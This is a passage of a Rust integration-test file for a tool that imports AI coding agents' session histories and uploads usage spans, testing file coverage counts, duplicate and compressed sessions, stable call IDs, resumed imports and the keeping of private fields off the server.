        fs::create_dir_all(path.parent().unwrap()).unwrap();
        let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
        fs::write(path, text).unwrap();
    };
    write(
        ".claude/projects/-work-site/s1.jsonl",
        &[json!({
            "type": "assistant", "sessionId": "s1", "cwd": "/work/site",
            "timestamp": "2026-12-24T00:00:01Z",
            "message": {"id": "m1", "role": "assistant", "model": "claude-model",
                "usage": {"input_tokens": 10, "output_tokens": 5}}
        })],
    );
    write(
        ".codex/sessions/2026/12/24/rollout-1.jsonl",
        &[
            json!({"timestamp": "2026-12-24T00:00:00Z", "type": "session_meta",
                "payload": {"id": "c1", "cwd": "/work/Billing Tool"}}),
            json!({"timestamp": "2026-12-24T00:00:01Z", "type": "turn_context",
                "payload": {"model": "codex-model", "cwd": "/work/other"}}),
            json!({"timestamp": "2026-12-24T00:00:04Z", "type": "event_msg",
                "payload": {"type": "token_count", "info": {
                    "last_token_usage": {"input_tokens": 50, "output_tokens": 8},
                    "total_token_usage": {"input_tokens": 50, "output_tokens": 8, "total_tokens": 58}}}}),
        ],
    );
    let mut rows = Vec::new();
    for agent in [Agent::Claude, Agent::Codex] {
        connect(&server, home, agent, "projects-key");
        import_history_with_options(home, agent, &whole_history(), None).unwrap();
        for span in uploaded_spans(&server) {
            if span_text(&span, "gentrail.usage.record") == Some("true") {
                // The history of these agents doesn't show failed calls.
                assert!(!span.to_string().contains("gentrail.usage.failed_calls"));
                rows.push((
                    agent.name(),
                    span_text(&span, "gentrail.session.project").map(str::to_owned),
                ));
            }
        }
    }
    assert_eq!(
        rows,
        [
            ("claude", Some("site".to_owned())),
            ("codex", Some("Billing Tool".to_owned())),
        ]
    );
}

fn write_rollout(path: &std::path::Path, session: &str) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    let lines = [
        json!({"timestamp": "2026-12-20T00:00:00Z", "type": "session_meta",
            "payload": {"id": session, "cwd": "/work/demo"}}),
        json!({"timestamp": "2026-12-20T00:00:01Z", "type": "turn_context",
            "payload": {"model": format!("{session}-model")}}),
        json!({"timestamp": "2026-12-20T00:00:04Z", "type": "event_msg",
            "payload": {"type": "token_count", "info": {
                "last_token_usage": {"input_tokens": 50, "output_tokens": 8},
                "total_token_usage": {"input_tokens": 50, "output_tokens": 8, "total_tokens": 58}}}}),
    ];
    let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
    fs::write(path, text).unwrap();
}

/// What Codex does to a session a week after its last change.
fn compress(path: &std::path::Path) {
    let packed = ruzstd::encoding::compress_to_vec(
        fs::File::open(path).unwrap(),
        ruzstd::encoding::CompressionLevel::Fastest,
    );
    fs::write(path.with_extension("jsonl.zst"), packed).unwrap();
    fs::remove_file(path).unwrap();
}

fn usage_trace_ids(server: &MockServer) -> BTreeMap<String, String> {
    uploaded_spans(server)
        .iter()
        .filter(|s| span_text(s, "gentrail.usage.record") == Some("true"))
        .map(|s| {
            (
                span_text(s, "gen_ai.request.model").unwrap().to_owned(),
                s["traceId"].as_str().unwrap().to_owned(),
            )
        })
        .collect()
}

#[test]
fn import_coverage_accounts_for_every_history_file_once() {
    let server = MockServer::start("coverage-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let active = home.join(".codex/sessions/2026/12/20");
    let archived = home.join(".codex/archived_sessions");
    let kept = "rollout-2026-12-20T01-00-00-kept.jsonl";
    let moved = "rollout-2026-12-20T02-00-00-moved.jsonl";
    write_rollout(&active.join(kept), "kept");
    write_rollout(&active.join(moved), "moved");
    // Codex compresses old sessions. A twin of a readable file isn't another
    // session, and neither is a second copy in the archive.
    let old = "rollout-2026-12-20T03-00-00-old.jsonl";
    write_rollout(&active.join(old), "old");
    compress(&active.join(old));
    fs::write(
        active.join("rollout-2026-12-20T06-00-00-cut.jsonl.zst"),
        b"",
    )
    .unwrap();
    fs::write(active.join("rollout-2026-12-20T07-00-00-x.jsonl.gz"), b"gz").unwrap();
    fs::write(active.join(format!("{kept}.zst")), b"zstd").unwrap();
    write_rollout(&archived.join(kept), "kept");
    // A session that never called a model, and one that can't be parsed.
    fs::write(
        active.join("rollout-2026-12-20T04-00-00-idle.jsonl"),
        "{\"type\":\"session_meta\",\"payload\":{\"id\":\"idle\"}}\nnot json\n",
    )
    .unwrap();
    fs::write(
        active.join("rollout-2026-12-20T05-00-00-bad.jsonl"),
        "not json\n",
    )
    .unwrap();
    connect(&server, home, Agent::Codex, "coverage-key");

    let options = ImportOptions {
        window_days: None,
        retry_base_ms: 0,
        ..ImportOptions::default()
    };
    let import = |options: &ImportOptions| {
        serde_json::to_value(
            import_history_with_options(home, Agent::Codex, options, None).unwrap(),
        )
        .unwrap()
    };
    let first = import(&options);
    assert_eq!(
        first["coverage"],
        json!({"found": 8, "imported": 3, "already_imported": 0, "excluded": 2,
            "unsupported": 1, "failed": 2, "lines_not_read": 2, "folders_not_read": 0})
    );
    let before = usage_trace_ids(&server);
    assert_eq!(before.len(), 3);
    assert_eq!(
        discover_local_session_counts(home, None),
        [(Agent::Codex, 7)],
        "all but the twin and the unsupported file"
    );

    // Codex moves a session here when it is archived. It stays one session.
    fs::rename(active.join(moved), archived.join(moved)).unwrap();
    let second = import(&options);
    assert_eq!(second["coverage"]["found"], 8);
    assert_eq!(second["coverage"]["already_imported"], 2);
    assert_eq!(second["coverage"]["imported"], 1);
    let after = usage_trace_ids(&server);
    assert_eq!(after.get("moved-model"), before.get("moved-model"));

    // Compressing a session doesn't make it another one, in either folder.
    compress(&active.join(kept));
    compress(&archived.join(moved));
    let third = import(&options);
    assert_eq!(third["coverage"]["found"], 8);
    assert_eq!(third["coverage"]["already_imported"], 1);
    assert_eq!(third["coverage"]["imported"], 2);
    assert_eq!(
        third["coverage"]["excluded"], 2,
        "the archived copy of kept"
    );
    let after = usage_trace_ids(&server);
    assert_eq!(after.len(), 2);
    assert!(
        after
            .iter()
            .all(|(model, id)| before.get(model) == Some(id))
    );
    assert_eq!(import(&options)["coverage"]["already_imported"], 3);

    let output = isolated_command(support::gentrail_bin(), home)
        .args(["history-import", "--agent", "codex", "--all", "--dry-run"])
        .output()
        .unwrap();
    let text = String::from_utf8(output.stdout).unwrap();
    assert!(
        text.contains(
            "History files (codex): 8 found, 3 ready to import, 2 excluded (no model usage or tool calls in this window and scope, or a duplicate), 1 unsupported (compressed or unknown format), 2 failed. 2 line(s) could not be read.\n"
        ),
        "{text}"
    );
}

/// A model call of Claude Code. The message has one tool call, named after it.
fn claude_call(session: &str, id: &str) -> Value {
    json!({"type": "assistant", "sessionId": session, "cwd": "/work/demo", "isSidechain": true,
        "timestamp": "2026-12-28T10:00:00Z",
        "message": {"id": id, "role": "assistant", "model": format!("claude-{id}"),
            "content": [{"type": "tool_use", "id": id, "name": "Bash", "input": {}}],
            "usage": {"input_tokens": 5, "output_tokens": 2, "cache_creation_input_tokens": 7}}})
}

// Regression: a helper file in a folder of its own named that folder as its session, and one in
// two folders wasn't read. The live report of its calls names the real session.
#[test]
fn helper_files_belong_to_the_session_above_them_at_any_depth() {
    let server = MockServer::start("helper-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Claude, "helper-key");
    let project = home.join(".claude/projects/-work-demo");
    let write = |file: std::path::PathBuf, id: &str| {
        fs::create_dir_all(file.parent().unwrap()).unwrap();
        fs::write(file, format!("{}\n", claude_call("main", id))).unwrap();
    };
    write(project.join("main.jsonl"), "main");
    // The history folder has 32 levels at most: the project, the session, `subagents` and 29.
    let deepest = (0..29).fold(std::path::PathBuf::new(), |path, level| {
        path.join(format!("{level}"))
    });
    for (folder, id) in [
        ("".into(), "flat"),
        ("x".into(), "one"),
        ("workflows/wf_1".into(), "two"),
        // Only the first folder with this name is below the session.
        ("x/subagents".into(), "nested"),
        (deepest.clone(), "deepest"),
        (deepest.join("more"), "too-deep"),
    ] as [(std::path::PathBuf, &str); 6]
    {
        let folder = project.join("main/subagents").join(folder);
        write(folder.join(format!("agent-{id}.jsonl")), id);
    }
    for id in ["flat", "one", "two", "nested", "deepest"] {
        let event = json!({"hook_event_name": "PostToolUse", "session_id": "main",
            "agent_id": id, "tool_name": "Bash", "tool_use_id": id, "tool_input": {},
            "tool_response": "ok"});
        run_for_agent(
            &Scope::User,
            Some(home),
            Mode::Observe,
            Some(Agent::Claude),
            &mut event.to_string().as_bytes(),
        );
    }
    let live = observation_names(&observed_tools(&server));
    assert_eq!(live.len(), 5);

    let report = import_history_with_options(home, Agent::Claude, &whole_history(), None).unwrap();
    assert_eq!(report.coverage.imported, 6);
    assert_eq!(report.coverage.folders_not_read, 1);
    let spans = uploaded_spans(&server);
    assert!(
        spans
            .iter()
            .all(|span| span_text(span, "session.id") == Some("main"))
    );
    let calls: BTreeMap<_, _> = spans
        .iter()
        .filter(|span| span_text(span, "gentrail.usage.record") == Some("true"))
        .map(|span| {
            let model = span_text(span, "gen_ai.request.model").unwrap();
            (model, span_text(span, "gentrail.usage.subagent"))
        })
        .collect();
    assert_eq!(calls.len(), 6);
    assert!(calls.values().all(|subagent| *subagent == Some("true")));
    assert!(live.is_subset(&observation_names(&spans)));
    assert_eq!(
        discover_local_session_counts(home, None),
        [(Agent::Claude, 6)]
    );
}

// Regression: a linked folder and a file name in capitals were left out without a word.
#[cfg(unix)]
#[test]
fn history_behind_a_link_or_another_file_name_is_counted_and_never_read() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().join("home");
    let outside = temp.path().join("outside");
    let project = home.join(".claude/projects/-work-demo");
    fs::create_dir_all(project.join("main/subagents")).unwrap();
    fs::create_dir_all(project.join("other")).unwrap();
    fs::create_dir_all(&outside).unwrap();
    let line = |id: &str| format!("{}\n", claude_call("main", id));
    fs::write(project.join("main.jsonl"), line("main")).unwrap();
    fs::write(outside.join("agent-1.jsonl"), line("outside")).unwrap();
    fs::write(outside.join("notes.txt"), "text").unwrap();
    let import = || {
        let options = ImportOptions {
            dry_run: true,
            ..whole_history()
        };
        let report = import_history_with_options(&home, Agent::Claude, &options, None).unwrap();
        assert_eq!(report.usage_records_found, 1, "only the session itself");
        report.coverage
    };
    let link = |target: &std::path::Path, at: &str| {
        std::os::unix::fs::symlink(target, project.join(at)).unwrap();
    };
    // These hold no history.
    link(&outside.join("notes.txt"), "main/notes.txt");
    link(&outside.join("missing"), "main/missing");
    assert_eq!(
        import().summary("claude", true).unwrap(),
        "History files (claude): 1 found, 1 ready to import."
    );

    link(&outside, "other/subagents");
    link(&project, "main/subagents/loop");
    fs::write(
        project.join("main/subagents/agent-2.JSONL"),
        line("capitals"),
    )
    .unwrap();
    let coverage = import();
    assert_eq!(
        (coverage.found, coverage.imported, coverage.unsupported),
        (2, 1, 1)
    );
    assert_eq!(coverage.folders_not_read, 2);
    assert!(
        coverage
            .summary("claude", true)
            .unwrap()
            .ends_with("2 folder(s) could not be read.")
    );
}

// Regression: a line that releases up to 0.8.16 couldn't read changed the IDs of the calls
// below it once a release read it, so a workspace counted those calls again.
#[test]
fn a_line_that_became_readable_keeps_the_ids_of_all_other_calls() {
    let server = MockServer::start("odd-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Claude, "odd-key");
    let folder = home.join(".claude/projects/-work-demo");
    fs::create_dir_all(&folder).unwrap();
    let import = |odd: &[&str]| {
        let call = |id: &str| claude_call("main", id).to_string();
        let (before, after, last) = (call("before"), call("after"), call("last"));
        let mut lines = vec![before.as_str()];
        lines.extend(odd);
        lines.extend([after.as_str(), last.as_str()]);
        fs::write(folder.join("main.jsonl"), lines.join("\n") + "\n").unwrap();
        let report =
            import_history_with_options(home, Agent::Claude, &whole_history(), None).unwrap();
        (usage_trace_ids(&server), report.coverage.lines_not_read)
    };
    // The old releases numbered such a line like one that nobody can read.
    let (known, unread) = import(&["not json"]);
    assert_eq!((known.len(), unread), (3, 1));
    let good = claude_call("main", "odd");
    let (all, _) = import(&["not json", &good.to_string()]);

    let with = |pointer: &str, value: Value| {
        let mut line = good.clone();
        *line.pointer_mut(pointer).unwrap() = value;
        line
    };
    let with_metadata = |pointer: &str| {
        let mut line = good.clone();
        line.pointer_mut(pointer).unwrap()["metadata"] = json!("text");
        line.to_string()
    };
    let half = |line: Value| line.to_string().replace("HALF", r"cut \uD83D");
    let odd_lines = [
        with("/message/content", json!(["text"])).to_string(),
        with("/message/content", json!([null, 5, {"type": "text"}])).to_string(),
        with_metadata("/message/content/0"),
        with_metadata("/message"),
        {
            let mut line = good.clone();
            line["message"]["usage"]["cache_creation"] = json!(7);
            line.to_string()
        },
        half(with("/cwd", json!("/work/HALF"))),
        half(with("/cwd", json!("/work/HALF"))).replace("D83D", "de00"),
        half(with("/message/content", json!("HALF"))),
    ];
    for line in &odd_lines {
        let (ids, unread) = import(&[line]);
        assert_eq!((ids.len(), unread), (4, 0), "{line}");
        assert!(
            known.iter().all(|call| ids.get(call.0) == Some(call.1)),
            "{line}"
        );
        assert!(
            ids["claude-odd"] != all["claude-odd"],
            "its number is its own: {line}"
        );
        assert_eq!(import(&[line]).0, ids, "every import gives the same ID");
        // Claude Code repeats a message on several lines. The old releases sent the first
        // one that they could read.
        assert_eq!(import(&[line, &good.to_string()]).0, all, "{line}");
        assert_eq!(import(&[&good.to_string(), line]).0, all, "{line}");
    }

    // Two odd calls with nothing counted between them have IDs of their own.
    let second = odd_lines[0].replace(r#""id":"odd""#, r#""id":"odd-2""#);
    let lines = [odd_lines[0].as_str(), &second].join("\n") + "\n";
    fs::write(folder.join("main.jsonl"), lines).unwrap();
    import_history_with_options(home, Agent::Claude, &whole_history(), None).unwrap();
    let spans = uploaded_spans(&server);
    let ids: BTreeSet<_> = spans
        .iter()
        .map(|span| span["traceId"].as_str().unwrap())
        .collect();
    assert_eq!((spans.len(), ids.len()), (2, 2));

    // These are as unreadable as before.
    let twice = good.to_string().replacen('{', r#"{"cwd":"/work/demo","#, 1);
    for line in [twice, format!("{good}{good}")] {
        assert_eq!(import(&[&line]), (known.clone(), 1), "{line}");
    }
    // A whole emoji and an escaped backslash are no half characters.
    for cwd in [r"/work/\ud83d\ude00", r"/work/\\ud83d"] {
        let line = good.to_string().replace("/work/demo", cwd);
        assert_eq!(import(&[&line]).0, all, "{line}");
    }
}

/// Span IDs that the server holds, whatever run sent them.
fn stored_spans(server: &MockServer) -> BTreeSet<String> {
    otlp_spans(&server.received_otlp.lock().unwrap())
        .iter()
        .map(|span| format!("{}{}", span["traceId"], span["spanId"]))
        .collect()
}

#[test]
fn totals_match_the_server_after_an_interrupted_import_is_resumed() {
    let server = MockServer::start("resume-totals", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let sessions = home.join(".omp/agent/sessions");
    for i in 0..12 {
        let id = format!("s{i:02}");
        write_omp_session(&sessions, &format!("{id}.jsonl"), &id, "echo ok");
    }
    fs::write(sessions.join("old.jsonl.zst"), b"zstd").unwrap();
    fs::write(sessions.join("bad.jsonl"), "not json\n").unwrap();
    fs::write(sessions.join("empty.jsonl"), "{\"type\":\"session\"}\n").unwrap();
    connect(&server, home, Agent::Omp, "resume-totals");
    let run = || {
        isolated_command(support::gentrail_bin(), home)
            .args(["history-import", "--agent", "omp", "--all"])
            .args(["--concurrency", "1", "--batch-size", "3"])
            .output()
            .unwrap()
    };
    // Each session has three spans and fills a batch. The fifth one fails.
    let accepted = &[("Gentrail-Accepted-Spans", "3")];
    for _ in 0..4 {
        server.queue_trace_response("200 OK", accepted, "{}");
    }
    server.queue_trace_response("400 Bad Request", &[], "{}");
    let first = run();
    assert_eq!(first.status.code(), Some(2));
    let before = stored_spans(&server).len();
    assert_eq!(before, 12);

    let second = run();
    assert!(second.status.success());
    let text = String::from_utf8(second.stdout).unwrap();
    let stored = stored_spans(&server).len();
    assert_eq!(stored, 36);
    assert!(
        text.contains(
            "History files (omp): 15 found, 8 imported, 4 already imported, 1 excluded (no model usage or tool calls in this window and scope, or a duplicate), 1 unsupported (compressed or unknown format), 1 failed."
        ),
        "{text}"
    );
    assert!(
        text.contains(&format!(
            "All spans (omp): {stored}. This run submitted {}, and earlier runs uploaded {before} from the files already imported.\n",
            stored - before,
        )),
        "{text}"
    );

    // Nothing is left to send, and the total stays the same.
    let options = ImportOptions {
        resume: true,
        ..whole_history()
    };
    let third = import_history_with_options(home, Agent::Omp, &options, None).unwrap();
    assert_eq!(third.spans_submitted, 0);
    assert_eq!(third.spans_already_imported, stored);
}

#[test]
fn progress_accounts_for_every_file_while_the_import_runs() {
    let server = MockServer::start("progress-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let sessions = home.join(".omp/agent/sessions");
    let write = |range: std::ops::Range<usize>| {
        for i in range {
            let id = format!("s{i:02}");
            write_omp_session(&sessions, &format!("{id}.jsonl"), &id, "echo ok");
        }
    };
    write(0..5);
    connect(&server, home, Agent::Omp, "progress-key");
    let options = ImportOptions {
        batch_spans: 3,
        concurrency: 1,
        resume: true,
        ..whole_history()
    };
    import_history_with_options(home, Agent::Omp, &options, None).unwrap();
    write(5..25);
    fs::write(sessions.join("bad.jsonl"), "not json\n").unwrap();
    server.queue_trace_response("429 Too Many Requests", &[("Retry-After", "1")], "{}");
    server.queue_trace_response(
        "200 OK",
        &[("Gentrail-Accepted-Spans", "2")],
        r#"{"partialSuccess":{"rejectedSpans":"1"}}"#,
    );

    let seen = Mutex::new(Vec::new());
    let keep = |p: gentrail_local::saas::ImportProgress| seen.lock().unwrap().push(p);
    let report = import_history_with_options(home, Agent::Omp, &options, Some(&keep)).unwrap();
    let seen = seen.into_inner().unwrap();
    assert!(
        seen.windows(2)
            .all(|w| w[0].files.done() <= w[1].files.done())
    );
    for p in &seen {
        assert_eq!(p.files.found, 26, "the total is known from the start");
        assert!(p.files.done() <= p.files.found);
        assert_eq!(p.sessions_resumed, p.files.already_imported);
        assert_eq!(
            p.spans_submitted,
            p.spans_accepted + p.spans_rejected + p.spans_unverified
        );
    }
    // Files from the earlier run show up while there is still work to do.
    assert!(
        seen.iter()
            .any(|p| p.files.already_imported == 5 && p.files.done() < p.files.found)
    );
    // The wait counts down, although the server sends nothing to report.
    let waits: Vec<u64> = seen
        .iter()
        .map(|p| p.pause_ms)
        .filter(|ms| *ms > 0)
        .collect();
    assert!(waits.first() > waits.last(), "{waits:?}");
    let last = seen.last().unwrap();
    assert_eq!(last.files, report.coverage);
    assert_eq!(last.files.done(), 26);
    assert_eq!((last.spans_rejected, report.spans_rejected), (1, 1));
}

#[test]
fn an_agent_with_only_unsupported_history_is_still_reported() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let codex = home.join(".codex/sessions/2026/12/20");
    let agy = home.join(".gemini/antigravity-cli/conversations");
    fs::create_dir_all(&codex).unwrap();
    fs::create_dir_all(&agy).unwrap();
    fs::write(codex.join("rollout-1.jsonl.gz"), b"gz").unwrap();
    fs::write(agy.join("one.other"), b"unknown").unwrap();
    fs::write(agy.join("two.db-wal"), b"log").unwrap();
    let output = isolated_command(support::gentrail_bin(), home)
        .args([
            "history-import",
            "--agent",
            "all",
            "--all",
            "--dry-run",
            "--json",
        ])
        .output()
        .unwrap();
    let report: Value = serde_json::from_slice(&output.stdout).unwrap();
    let rows: Vec<_> = report["reports"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            (
                r["agent"].as_str().unwrap(),
                r["coverage"]["found"].as_u64(),
                r["coverage"]["unsupported"].as_u64(),
            )
        })
        .collect();
    assert_eq!(
        rows,
        [("codex", Some(1), Some(1)), ("agy", Some(1), Some(1))]
    );
}

#[test]
fn supporting_requests_are_matched_by_id_and_never_added_to_usage() {
    let server = MockServer::start("supporting-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let omp = home.join(".omp/agent/sessions/-demo-");
    fs::create_dir_all(&omp).unwrap();
    let at = |second: u8| format!("2026-12-24T00:00:{second:02}Z");
    let usage = |input: u64, cost: Option<f64>| {
        let mut usage = json!({"input": input, "output": 10, "cacheRead": 0, "cacheWrite": 0});
        if let Some(total) = cost {
            usage["cost"] = json!({"total": total});
        }
        usage
    };
    let chat = |id: &str, second, input| {
        json!({"type": "message", "id": id, "timestamp": at(second), "message": {
            "role": "assistant", "model": "chat-model", "usage": usage(input, Some(0.5)), "content": []}})
    };
    let support = |id: &str, second, input, cost| {
        json!({"type": "model_usage", "id": id, "timestamp": at(second), "purpose": "title",
            "provider": "demo", "model": "small-model", "usage": usage(input, cost)})
    };
    let write = |name: &str, header: Value, entries: &[Value]| {
        let text: String = std::iter::once(&header)
            .chain(entries)
            .map(|entry| format!("{entry}\n"))
            .collect();
        fs::write(omp.join(name), text).unwrap();
    };
    write(
        "main.jsonl",
        json!({"type": "session", "id": "main"}),
        &[
            support("title", 1, 90, Some(0.001)),
            chat("answer", 2, 990),
            support("search", 3, 190, Some(0.0025)),
            // The request behind an answer that is already in the usage.
            support("answer", 2, 990, Some(0.5)),
            // Runs on this computer, so there are no tokens to count.
            json!({"type": "model_usage", "id": "local", "timestamp": at(4),
                "model": "tiny", "usage": {"input": 0, "output": 0}}),
            // Only IDs that also agree on the time are the same request.
            support("title", 9, 40, Some(0.0005)),
        ],
    );
    // A fork copies earlier entries with the same IDs.
    write(
        "fork.jsonl",
        json!({"type": "session", "id": "fork", "parentSession": "main", "forkTrigger": "fork"}),
        &[
            support("title", 1, 90, Some(0.001)),
            chat("answer", 2, 990),
            chat("next", 5, 490),
        ],
    );
    connect(&server, home, Agent::Omp, "supporting-key");
    let report = import_history_with_options(home, Agent::Omp, &whole_history(), None).unwrap();
    assert_eq!(
        serde_json::to_value(&report).unwrap()["supporting_requests"],
        json!({
            "included": {"requests": 2, "tokens": 1500, "recorded_cost_usd": 1.0},
            "included_copies": {"requests": 1, "tokens": 1000, "recorded_cost_usd": 0.5},
            "overlapping": {"requests": 2, "tokens": 1100, "recorded_cost_usd": 0.501},
            "excluded": {"requests": 3, "tokens": 350, "recorded_cost_usd": 0.004},
        })
    );
    let spans = uploaded_spans(&server);
    assert!(
        !serde_json::to_string(&spans)
            .unwrap()
            .contains("small-model")
    );
    assert_eq!(report.usage_records_found, 3);

    let run = |extra: &[&str]| {
        let output = isolated_command(support::gentrail_bin(), home)
            .args(["history-import", "--agent", "omp", "--all"])
            .args(extra)
            .output()
            .unwrap();
        String::from_utf8(output.stdout).unwrap()
    };
    let text = run(&["--dry-run"]);
    assert!(
        text.contains("Supporting requests (omp): 3 not included (350 tokens, under $0.01 recorded by omp), 2 already counted (1100 tokens, $0.50 recorded by omp). These are calls such as titles, search and compaction. They aren't confirmed extra charges.\n"),
        "{text}"
    );
    assert!(
        text.contains("Repeated requests (omp): 1 model usage record(s) also appear in another session file, as after a fork (1000 tokens, $0.50 recorded by omp). They are sent once per file.\n"),
        "{text}"
    );

    // A missing price is unknown, not free.
    write(
        "unpriced.jsonl",
        json!({"type": "session", "id": "unpriced"}),
        &[support("recap", 7, 20, None)],
    );
    let text = run(&["--dry-run"]);
    assert!(
        text.contains("4 not included (380 tokens, cost not recorded for all)"),
        "{text}"
    );

    // Other agents don't record these calls. Report nothing rather than zero.
    let claude = import_history_with_options(
        home,
        Agent::Claude,
        &ImportOptions {
            dry_run: true,
            ..whole_history()
        },
        None,
    )
    .unwrap();
    assert!(
        serde_json::to_value(&claude)
            .unwrap()
            .get("supporting_requests")
            .is_none()
    );
}

/// The only fields about omp's requests beside the conversation and approvals.
const SIDE_FIELDS: [&str; 7] = [
    "gentrail.approvals.denied_no_ui",
    "gentrail.approvals.requests",
    "gentrail.approvals.tools",
    "gentrail.usage.supporting.cost_micros",
    "gentrail.usage.supporting.purposes",
    "gentrail.usage.supporting.requests",
    "gentrail.usage.supporting.unpriced",
];

fn attribute_keys(spans: &[Value]) -> BTreeSet<String> {
    let attributes = spans
        .iter()
        .flat_map(|s| s["attributes"].as_array().unwrap());
    attributes
        .map(|a| a["key"].as_str().unwrap().to_owned())
        .collect()
}

/// Adds up the records. By purpose: requests, cost and requests without a price.
/// By tool: approvals, and those that nobody could answer.
type SideCounts = (BTreeMap<String, [i64; 3]>, BTreeMap<String, [i64; 2]>);

fn side_counts(spans: &[Value]) -> SideCounts {
    fn add<const N: usize>(
        to: &mut BTreeMap<String, [i64; N]>,
        span: &Value,
        names: &str,
        keys: [&str; N],
    ) {
        let list = |key: &str| {
            let found = span["attributes"].as_array().unwrap().iter();
            let found = found.filter(|a| a["key"] == key).collect::<Vec<_>>();
            assert_eq!(found.len(), 1, "{key} in {span}");
            found[0]["value"]["arrayValue"]["values"]
                .as_array()
                .unwrap()
                .clone()
        };
        let names = list(names);
        for (index, key) in keys.into_iter().enumerate() {
            let numbers = list(key);
            assert_eq!(numbers.len(), names.len());
            for (name, number) in names.iter().zip(numbers) {
                let number = &number["intValue"];
                let number = number.as_i64().or_else(|| number.as_str()?.parse().ok());
                let name = name["stringValue"].as_str().unwrap().to_owned();
                to.entry(name).or_insert([0; N])[index] += number.unwrap();
            }
        }
    }
    let mut counts = SideCounts::default();
    for span in spans {
        let keys = attribute_keys(std::slice::from_ref(span));
        if keys.iter().any(|key| SIDE_FIELDS.contains(&key.as_str())) {
            assert!(keys.contains("gentrail.usage.record"));
            add(
                &mut counts.0,
                span,
                SIDE_FIELDS[4],
                [SIDE_FIELDS[5], SIDE_FIELDS[3], SIDE_FIELDS[6]],
            );
            add(
                &mut counts.1,
                span,
                SIDE_FIELDS[2],
                [SIDE_FIELDS[1], SIDE_FIELDS[0]],
            );
        }
    }
    counts
}

fn side_request(id: &str, purpose: &str, model: &str, usd: f64) -> Value {
    json!({"type": "model_usage", "id": id, "purpose": purpose, "model": model,
        "completion": {"prompt": "PRIVATE_PROMPT", "reply": "PRIVATE_REPLY"},
        "errorMessage": "PRIVATE_ERROR",
        "usage": {"input": 1000, "output": 100, "cost": {"total": usd}}})
}

fn approval(tool: &str, approved: bool, reason: &str) -> Value {
    json!({"type": "custom", "customType": "tool_approval_resolved", "data": {
        "toolCallId": "PRIVATE_CALL", "toolName": tool, "approved": approved, "by": "local",
        "command": "PRIVATE_COMMAND", "path": "/PRIVATE/file", "reason": reason}})
}

fn side_answer(id: &str) -> Value {
    json!({"type": "message", "id": id, "message": {"role": "assistant", "model": "chat-model",
        "usage": {"input": 10, "output": 5}, "content": []}})
}

fn side_time(second: usize) -> Value {
    json!(format!("2026-12-24T00:00:{second:02}Z"))
}

/// Writes one omp or pi session. Record `n` is from second `n` if it has no time.
fn write_side_session(home: &std::path::Path, agent: &str, header: &Value, records: &[Value]) {
    let folder = home.join(format!(".{agent}/agent/sessions/-demo-"));
    fs::create_dir_all(&folder).unwrap();
    let mut text = format!("{header}\n");
    for (second, record) in records.iter().enumerate() {
        let mut record = record.clone();
        if record["timestamp"].is_null() {
            record["timestamp"] = side_time(second);
        }
        text.push_str(&format!("{record}\n"));
    }
    fs::write(folder.join("session.jsonl"), text).unwrap();
}

const NO_UI: &str = "no interactive UI available";

#[test]
fn a_person_gets_the_counts_of_the_scan_and_nothing_else_about_a_request() {
    let server = MockServer::start("side-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Omp, "side-key");
    let header = json!({"type": "session", "id": "main", "timestamp": "2026-12-24T00:00:00Z"});
    let at = |second: usize, mut record: Value| {
        record["timestamp"] = side_time(second);
        record
    };
    let records = [
        side_request("a", "title", "small-model", 0.001),
        side_answer("answer-1"),
        side_request("b", "composer-prediction", "small-model", 1.25),
        side_request("c", "composer-prediction", "small-model", 0.5),
        // No recorded cost. One model has a list price.
        side_request("d", "recap", "claude-haiku-4-5", 0.0),
        side_request("e", "recap", "unpriced-model", 0.0),
        // Not a purpose of omp, so the text stays on this computer.
        side_request("f", "PRIVATE purpose", "small-model", 0.25),
        approval("bash", false, NO_UI),
        approval("bash", true, ""),
        side_answer("answer-2"),
        // The request behind the next answer, and one that is written twice.
        at(17, side_request("answer-3", "title", "chat-model", 0.5)),
        side_request("g", "title", "small-model", 0.002),
        at(11, side_request("g", "title", "small-model", 0.002)),
        approval("mcp__demo__run", false, NO_UI),
        approval("mcp__demo__run", false, "denied by user"),
        approval("mcp__demo__run", false, "PRIVATE_REASON"),
        at(17, side_answer("answer-3")),
        side_request("h", "title", "small-model", 0.004),
        approval("bash", false, NO_UI),
    ];
    let send = |records: &[Value]| {
        write_side_session(home, "omp", &header, records);
        import_history_with_options(home, Agent::Omp, &whole_history(), None).unwrap();
        let first = uploaded_spans(&server);
        import_history_with_options(home, Agent::Omp, &whole_history(), None).unwrap();
        assert_eq!(first, uploaded_spans(&server), "a second import differs");
        first
    };
    let scanned = || {
        let output = isolated_command(support::gentrail_bin(), home)
            .args(["scan", "--json", "--as-of", "2026-12-25T00:00:00Z"])
            .args(["--home", home.to_str().unwrap()])
            .output()
            .unwrap();
        let report: Value = serde_json::from_slice(&output.stdout).unwrap();
        let purposes = report["usage"]["supporting_requests"]["by_purpose"].as_object();
        let purposes = purposes.into_iter().flatten().map(|(purpose, usage)| {
            let known = purpose != "unknown";
            let name = if known { purpose } else { "other" };
            let usd = usage["estimated_cost_usd"].as_f64().unwrap_or(0.0);
            let requests = usage["requests"].as_i64().unwrap();
            (name.to_owned(), [requests, (usd * 1e6).round() as i64])
        });
        purposes.collect::<BTreeMap<_, _>>()
    };

    // A run can be killed after any record. Then the numbers are too low.
    for end in 0..=records.len() {
        let (sent, tools) = side_counts(&send(&records[..end]));
        let scanned = scanned();
        let known = |purpose: &String| scanned.get(purpose).copied().unwrap_or_default();
        for (purpose, [requests, cost, _]) in &sent {
            // The scan can't know yet that this one belongs to an answer.
            assert!(
                *requests <= known(purpose)[0] && *cost <= known(purpose)[1],
                "{purpose} {sent:?} {scanned:?}"
            );
        }
        let denials = |tool: &str| {
